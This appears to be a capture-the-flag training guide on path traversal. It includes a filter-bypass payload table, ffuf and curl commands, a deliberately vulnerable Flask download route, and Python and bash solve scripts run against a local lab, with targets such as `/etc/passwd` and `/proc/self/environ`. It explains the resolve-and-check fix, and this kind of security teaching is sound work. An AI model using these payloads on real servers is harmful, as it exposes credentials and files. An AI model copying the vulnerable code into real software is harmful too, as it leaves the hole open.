# Path Traversal (Directory Traversal)

> **Category:** Web · Server-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s18_traversal.py` (verified ✔)
> **Related:** [16 LFI](../../challenge-types/local-file-inclusion/README.md) (inclusion executes; traversal reads) · [19 Upload](../../challenge-types/file-upload-vulnerabilities/README.md)
> **Practice first:** exercise W18 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** A filename from the user is joined to a base directory and **read or written** without ensuring the final path stays inside that directory. `../` climbs out.
- **Objective:** Read files outside the intended folder (source, config, `/etc/passwd`, flag files); sometimes write files (upload or zip-slip).
- **Concepts:** Relative paths, path normalisation, filter bypasses (non-recursive stripping, encoding), OS differences.
- **Why organisers use it:** Common real bug; it tests careful filter analysis.
- **Difficulty:** Beginner (no filter) to Intermediate (stacked filters, encodings).

## Recognition
- **Parameters:** `?file=`, `?name=`, `?download=`, `?path=`, `?doc=`, `?img=`, or path segments (`/files/report.pdf`, `/static/<path>`).
- **Descriptions:** "Download your reports", "We sanitise file names", "Only files in /downloads are accessible".
- **Signals:** The parameter value is a file name with extension; errors mention paths (`FileNotFoundError: /app/data/...`).
- **Distinguish from LFI:** requesting a `.php`/`.py` source file **returns its source** (read), whereas LFI executes it.

## Prerequisites
- **Essential:** `../` = parent directory; enough `../` reaches `/` (extra ones are harmless at root). Absolute paths can override joins: in Python, `os.path.join('/base', '/etc/passwd')` → `/etc/passwd`!
- **Helpful (filter bypasses):**

| Filter | Bypass |
|---|---|
| `replace('../','')` once | `....//` → `../`; `..././` → `../` |
| blocks `../` literally | URL-encode `%2e%2e%2f`; double-encode `%252e%252e%252f`; `..%2f` |
| blocks leading `/` | relative climbs only |
| must start with `/var/www/files/` | `/var/www/files/../../../etc/passwd` |
| must end with `.pdf` | `../../flag.txt%00.pdf` (old runtimes); look for logic that checks but doesn't use the suffix |
| Windows | `..\`, `..%5c`, mixed slashes |

- **Advanced:** Path normalisation differences between proxy and app (`/static/..%2f..%2fetc/passwd`), nginx alias off-by-slash (`location /files { alias /data/; }` → `/files../`), zip-slip (archive entries named `../../x`).

## Tools
| Tool | Use | Command |
|---|---|---|
| curl `--path-as-is` | Send `../` without client normalisation | `curl --path-as-is 'http://t/static/../../etc/passwd'` |
| Burp Repeater | Iterate encodings | — |
| ffuf + traversal list | Automate bypass variants | `ffuf -u 'http://t/dl?name=FUZZ' -w seclists/Fuzzing/LFI/LFI-Jhaddix.txt -mr 'root:'` |
| `response_analyzer.py` | Compare filter behaviour per variant | `-p` per bypass |

### Scripts and automation
- **Variant generator** for a target file (pipe into `response_analyzer.py -P`):
  ```python
  t = "secret/traversal_flag.txt"
  for d in range(1, 7):
      for up in ["../", "....//", "..././", "..%2f", "%2e%2e%2f", "%252e%252e%252f", "..\\"]:
          print(up * d + t)
  ```
  `python3 gen.py > trav.txt && python3 response_analyzer.py "http://t/files/download?name=FUZZ" -P trav.txt --no-encode`

## Solving workflow
1. **Baseline:** download a legitimate file and note its relative name.
2. **Plain traversal:** `../../../../etc/passwd` and an absolute `/etc/passwd`. *Expect:* `root:x:0:0` means done.
3. **If blocked or 404, characterise the filter** with a request whose outcome you can predict *if* your hypothesis is true. Example: if `../` is stripped once, then `..././downloads/report.txt` becomes `../downloads/report.txt`, which should **succeed**.
4. **Apply the matching bypass** from the table.
5. **Locate targets:** `/etc/passwd` (proof), the app's source (`/proc/self/cwd/app.py`, `../app.py`), config (`.env`, `config.py`), and the flag (`/flag`, `/flag.txt`, `../secret/...`; read the source to find it).
6. **Use `/proc/self/`** when you don't know paths: `/proc/self/cmdline` (how the app was started), `/proc/self/environ` (env vars), `/proc/self/cwd/` (app directory).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Download your quarterly reports. We remove `../` from file names, so you can't escape the downloads folder."* Target: `http://localhost:5000/files/download?name=report.txt`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/injection.py:download -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.get("/files/download")
def download():
    name = request.args.get("name", "")
    name = name.replace("../", "")                         # non-recursive strip: the bug
    target = FILES / name
    try:
        return Response(target.read_bytes(), mimetype="text/plain")
    except (FileNotFoundError, IsADirectoryError):
        return "not found\n", 404
```
<!-- END lab-source routes/injection.py:download -->

**Solve script:**
<!-- BEGIN demo-code s18 -->
_File: `challenges/web/scripts/lab/solves/s18_traversal.py`_

```python
"""18 Path traversal: the filter strips '../' once, so '....//' collapses into '../'."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/files/download"


def dl(name):
    r = requests.get(URL, params={"name": name})
    return r.status_code, r.text.strip()[:120]


step("Normal use")
show("report.txt", dl("report.txt"))
step("Plain traversal")
show("../../secret/traversal_flag.txt", dl("../../secret/traversal_flag.txt"))
step("404 even though the file exists two levels up. Hypothesis: '../' is removed once")
step("Test: '..././downloads/report.txt' becomes '../downloads/report.txt' only if that's true")
show("..././downloads/report.txt", dl("..././downloads/report.txt"))
step("'....//' minus one '../' leaves '../'")
code, body = dl("....//....//secret/traversal_flag.txt")
show("....//....//secret/traversal_flag.txt", (code, body))
done(find_flag(body))
```
<!-- END demo-code s18 -->

**Actual output:**
<!-- BEGIN demo-output s18 -->
```text
$ python3 solves/s18_traversal.py
[*] Normal use
    report.txt: (200, 'Q3 report: all good.')
[*] Plain traversal
    ../../secret/traversal_flag.txt: (404, 'not found')
[*] 404 even though the file exists two levels up. Hypothesis: '../' is removed once
[*] Test: '..././downloads/report.txt' becomes '../downloads/report.txt' only if that's true
    ..././downloads/report.txt: (200, 'Q3 report: all good.')
[*] '....//' minus one '../' leaves '../'
    ....//....//secret/traversal_flag.txt: (200, 'FLAG{strip_once_bypass_twice}')
[+] FLAG: FLAG{strip_once_bypass_twice}
```
<!-- END demo-output s18 -->

**Interpretation:** Plain `../../secret/...` → 404. Hypothesis: `../` is stripped once. The test `..././downloads/report.txt` is designed to succeed **only** if that's true: stripping the single `../` inside `..././` leaves `../`, and `../downloads/report.txt` from inside `downloads/` points back to the same report, which returns 200. Hypothesis confirmed, so `....//....//secret/traversal_flag.txt` collapses to `../../secret/traversal_flag.txt` and returns the flag.

**Why it works:** `str.replace` makes one left-to-right pass and doesn't re-scan the result, so removing a pattern can *create* a new instance of it. A correct fix resolves the final path (`Path(base, name).resolve()`) and checks it is still inside `base`.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s18 -->
_File: `challenges/web/scripts/lab/solves/s18_traversal.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 18 Path traversal from a Kali terminal: plain ../ is stripped once, so ....// collapses into ../ (curl --path-as-is not needed: it's a parameter).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/files/download
for n in ../../secret/traversal_flag.txt ..././downloads/report.txt ....//....//secret/traversal_flag.txt; do
  printf '%-42s -> %s\n' "$n" "$(curl -s -o /tmp/wk/w18 -w '%{http_code}' -G $U --data-urlencode "name=$n")"
done
cat /tmp/wk/w18; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w18 | head -1)"
```
<!-- END demo-kali s18 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s18 -->
```text
$ bash solves/s18_traversal.sh
../../secret/traversal_flag.txt            -> 404
..././downloads/report.txt                 -> 200
....//....//secret/traversal_flag.txt      -> 200
FLAG{strip_once_bypass_twice}

[+] FLAG: FLAG{strip_once_bypass_twice}
```
<!-- END demo-kali-output s18 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Client-side normalisation:** browsers and curl collapse `../` in the *path*. Use `--path-as-is` or Burp. (Query parameters aren't normalised.)
- **Double-encoding mistakes:** `--no-encode` in tools when your payload is already encoded.
- **Wrong depth:** add more `../` (they're harmless at `/`).
- **Assuming 404 means no traversal:** it may mean the right depth but the wrong filename. Test with a file you know exists.
- **Dead end:** the resolved-path check is in place (every variant gives the same error). Look for symlinks inside the folder, or other parameters.

### Advanced techniques and variations
- **Zip-slip on upload/extract:** create an archive containing `../../app/templates/index.html` to overwrite files (Python: `zipfile` with a crafted `ZipInfo.filename`).
- **Write traversal:** upload filename `../../app/static/x.html` (combine with [19](../../challenge-types/file-upload-vulnerabilities/README.md)).
- **Python `os.path.join` absolute override:** `name=/etc/passwd` beats a base directory.
- **nginx alias misconfiguration:** `GET /static../app.py`.
- **Java `getResource` / Spring static handlers:** `..;/` (Tomcat path parameter) bypasses.

## Quick reference
| | |
|---|---|
| **Recognise** | file-name parameter; "download"; "we sanitise names" |
| **First 3 actions** | `../../../../etc/passwd` · absolute `/etc/passwd` · predictable-outcome test to identify the filter |
| **Tools** | curl `--path-as-is`, Burp, ffuf traversal lists, response_analyzer.py |
| **Key payloads** | `....//....//etc/passwd` · `..%2f..%2fetc/passwd` · `%252e%252e%252f` · `/proc/self/cwd/app.py` · `/proc/self/environ` |
| **Next steps** | read source → find flag path/secrets → other bugs |
| **Pitfalls** | client normalisation, depth, encoding layers |
